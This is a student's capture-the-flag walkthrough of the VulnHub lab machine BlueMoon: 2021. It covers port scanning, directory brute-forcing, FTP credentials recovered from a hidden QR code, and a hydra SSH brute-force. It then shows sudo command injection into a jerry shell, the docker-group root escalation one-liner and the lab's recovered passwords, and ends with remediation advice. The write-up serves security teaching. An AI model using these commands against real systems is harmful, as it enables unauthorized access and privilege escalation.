# BlueMoon: 2021 — System Hacking Walkthrough

## Student & Assignment Details
| Field | Details |
| :--- | :--- |
| **Student Name** | Ahmad Danial Syahir |
| **Student ID** | 52215125330 |
| **Class** | LO BO4 |
| **Machine Name** | BlueMoon: 2021 (VulnHub) |
| **Author** | Kirthik-[H4ck3r] |
| **Target IP** | `192.168.56.103` |
| **OS / Kernel** | Debian Linux (`4.19.0-14-amd64`) |
| **Objective** | Obtain `root` access and capture `root.txt` |

---

## 1. Reconnaissance & Host Discovery

### ARP Subnet Scan
Scanning the VirtualBox host-only network (`192.168.56.0/24`) discovered two active hosts (`192.168.56.100` and `192.168.56.103`). Checking `192.168.56.100` showed all 65,535 TCP ports closed, confirming `192.168.56.103` as the target machine.

<img width="775" height="635" alt="A1796403533920_image" src="https://github.com/user-attachments/assets/52be3226-adc4-4a2c-80a0-305d81ebb6b1" />

### Full TCP Port & Service Scan (`Nmap`)
Running a full-port service version scan against `192.168.56.103` identified three open services:

```bash
nmap -sV -p- 192.168.56.103
```

| Port | State | Service | Version |
| :--- | :--- | :--- | :--- |
| `21/tcp` | open | FTP | `vsftpd 3.0.3` |
| `22/tcp` | open | SSH | `OpenSSH 7.9p1 Debian 10+deb10u2` |
| `80/tcp` | open | HTTP | `Apache httpd 2.4.38 (Debian)` |

<img width="829" height="284" alt="B1796403606118_image" src="https://github.com/user-attachments/assets/ebede266-f155-49f8-a560-31a620913edf" />

---

## 2. Web & FTP Enumeration

### Web Application Inspection (`Port 80`)
Browsing to `http://192.168.56.103` displayed a landing page titled **BlueMoon:2021** with the message `"Are You Ready To Play With Me .....!"`.

<img width="951" height="738" alt="C1796403684912_image" src="https://github.com/user-attachments/assets/6ee9ed4e-c8a2-4f9d-ab78-4ff7a615303c" />

### Directory Brute-Forcing (`Gobuster`)
An initial scan with `common.txt` only returned `/index.html`, and a targeted FTP NSE scan (`nmap -sV -sC -p21 192.168.56.103`) confirmed anonymous FTP login was disabled. Running a deeper directory scan with `directory-list-2.3-medium.txt` uncovered a hidden directory at `/hidden_text`:

```bash
gobuster dir -u [http://192.168.56.103](http://192.168.56.103) -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html -t 50
```

<img width="876" height="733" alt="D1796403895981_image" src="https://github.com/user-attachments/assets/5ff2cba5-f3d0-45cc-874f-e84c0c6e7a89" />
<img width="801" height="267" alt="E1796404021407_image" src="https://github.com/user-attachments/assets/d170890d-1ed1-4631-a571-b2225a336e3f" />
<img width="944" height="989" alt="F1796406323633_image" src="https://github.com/user-attachments/assets/444f2a8f-ca78-4aeb-bd4d-bdd7b131b6db" />
### Discovering & Decoding the Hidden QR Code (`http://192.168.56.103/hidden_text`)
Visiting `/hidden_text` displayed a maintenance notice (`Maintanance!`), and inspecting the page source via `curl` revealed a hidden link pointing to `.QR_C0d3.png`:

```bash
curl -s [http://192.168.56.103/hidden_text](http://192.168.56.103/hidden_text)
```

```html
<p><a href=".QR_C0d3.png">Thank You ... </a></p>
```

<img width="531" height="400" alt="G1796406356062_image" src="https://github.com/user-attachments/assets/19e79a8a-391c-4d6b-be77-0d233a1a64a6" />
<img width="937" height="819" alt="H1796406445599_image" src="https://github.com/user-attachments/assets/305f5260-ab06-4614-87d2-f1d9452b5769" />

Downloading and scanning `.QR_C0d3.png` revealed a bash script snippet containing hardcoded FTP credentials:

```bash
#!/bin/bash

HOST=ip
USER=userftp
PASSWORD=ftpp@ssword

ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

<img width="948" height="644" alt="i1796406503734_image" src="https://github.com/user-attachments/assets/a8bd0915-fb42-4eed-8972-0f2e27fb1e29" />
<img width="656" height="1280" alt="WhatsApp Image 2026-12-05 at 2 20 54 AM" src="https://github.com/user-attachments/assets/a20ec337-a293-46ac-b681-509963bab5a3" />

### FTP Enumeration (`Port 21`)
Logging into FTP as `userftp` using the password `ftpp@ssword` revealed two files (`information.txt` and `p_lists.txt`), which were downloaded via `get`:

```bash
ftp 192.168.56.103
# Name: userftp
# Password: ftpp@ssword
ftp> ls -la
ftp> get information.txt
ftp> get p_lists.txt
```

<img width="743" height="473" alt="k1796406741857_image" src="https://github.com/user-attachments/assets/80c1d11f-518c-49a2-beec-1cde986f3501" />
<img width="952" height="716" alt="LL1796406780308_image" src="https://github.com/user-attachments/assets/9224c732-c046-4bfe-b806-ebae4dafbfd1" />
Reading both files exposed the target username `robin` alongside a custom password wordlist (`p_lists.txt`):

```bash
cat information.txt
# Hello robin ... !
# I'm Already Told You About Your Password Weekness. I will give a Password list...

cat p_lists.txt
```

<img width="952" height="716" alt="LL1796406780308_image" src="https://github.com/user-attachments/assets/aa2db123-56b3-41df-af04-6456c31bfee3" />

---

## 3. Initial Access (`robin`)

### Brute-Forcing SSH with `Hydra`
Using `hydra` with the username `robin` and the recovered `p_lists.txt` wordlist against SSH (`port 22`) found the valid password `k4rv3ndh4nh4ck3r`:

```bash
hydra -l robin -P p_lists.txt ssh://192.168.56.103
```

<img width="892" height="281" alt="MM1796406815432_image" src="https://github.com/user-attachments/assets/0478591f-c559-4bc9-9041-2b0a301cc676" />

### SSH Login & Local Enumeration
Authenticating over SSH as `robin` (`ssh robin@192.168.56.103`) provided initial shell access, where checking `id`, `whoami`, and `sudo -l` revealed a privilege escalation path to `jerry`:

```bash
ssh robin@192.168.56.103
id
whoami
sudo -l
```

<img width="955" height="471" alt="2a18bfbc1d-d4a7-48ea-8508-47a629cce589" src="https://github.com/user-attachments/assets/74bcdff7-3991-4773-a370-7f5db2738ed5" />

---

## 4. Lateral Movement (`robin` → `jerry`)

### Analyzing `sudo -l` and `feedback.sh`
The `sudo -l` output showed that `robin` could execute `/home/robin/project/feedback.sh` as user `jerry` without a password:

```text
User robin may run the following commands on bluemoon:
    (jerry) NOPASSWD: /home/robin/project/feedback.sh
```

Inspecting `/home/robin/project/feedback.sh` revealed a command injection vulnerability where user input stored in `$feedback` is executed directly as a shell command:

```bash
#!/bin/bash

clear
echo -e "Script For FeedBack\n"

read -p "Enter Your Name : " name
echo ""
read -p "Enter You FeedBack About This Target Machine : " feedback
echo ""
$feedback 2>/dev/null

echo -e "\nThanks For Your FeedBack ... !\n"
```

Because `$feedback` is executed directly (`$feedback 2>/dev/null`), any command entered at the second prompt executes under `jerry`'s privileges.

<img width="604" height="262" alt="3c97d12eaf-deb3-462f-8aa6-7bf04c846924" src="https://github.com/user-attachments/assets/8063195d-118a-424a-90c5-62aa1ff461d9" />

### Exploiting `feedback.sh` for a `jerry` Shell
Running the script via `sudo -u jerry` and entering `/bin/bash` at the feedback prompt spawned a shell as `jerry`, which was stabilized into an interactive PTY using Python:

```bash
sudo -u jerry /home/robin/project/feedback.sh
# Enter Your Name : test
# Enter You FeedBack About This Target Machine : /bin/bash

python3 -c 'import pty; pty.spawn("/bin/bash")'
whoami
id
```

<img width="910" height="331" alt="3d079b9afc-c564-4f79-8e05-c52aa278f59d" src="https://github.com/user-attachments/assets/3089a4ee-62eb-4f38-8b9d-59fe981b4500" />
---

## 5. Privilege Escalation (`jerry` → `root`)

### Enumerating `jerry`'s Group Memberships
Running `id` as `jerry` revealed membership in the `docker` group (`114(docker)`):

```text
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
```

Checking `docker images` confirmed that `alpine:latest` was already cached locally on the host.

### Exploiting `docker` Group Access
Because members of the `docker` group can mount host directories into containers, mounting the host root filesystem (`/`) into `/mnt` inside an `alpine` container and running `chroot` granted a `root` shell on the underlying host:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
id
```

---

## 6. Proof of Root & Flag

Navigating to `/root` and reading `/root/root.txt` confirmed full `root` compromise (`uid=0(root)`):

```bash
ls -la /root
cat /root/root.txt
```

**Root Flag:**
```text
Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}
```

<img width="928" height="815" alt="3F61dab2fe-d1c1-4ba9-886f-fe4f0e10d448" src="https://github.com/user-attachments/assets/b3c94821-2ccb-4094-a4b7-5f67a6ad18a3" />

---

## 7. Remediation Recommendations

1. **Remove Sensitive Data from Web & FTP Services:** Avoid hiding credentials inside obscure web paths or QR codes, and remove plaintext password lists (`p_lists.txt`) from accessible FTP directories.
2. **Enforce Strong Password Policies:** Replace weak dictionary-based SSH passwords (`k4rv3ndh4nh4ck3r`) with strong, randomly generated passwords or key-based authentication.
3. **Fix Command Injection & Restrict `sudo` Rules:** Never execute unsanitized user input (`$feedback`) directly as a shell command. Validate and quote all variables, and restrict `NOPASSWD` `sudo` permissions to hardened, non-interactive binaries.
4. **Restrict `docker` Group Membership:** Remove non-administrative users such as `jerry` from the `docker` group, as Docker daemon access allows mounting the host filesystem and escalating directly to `root`.
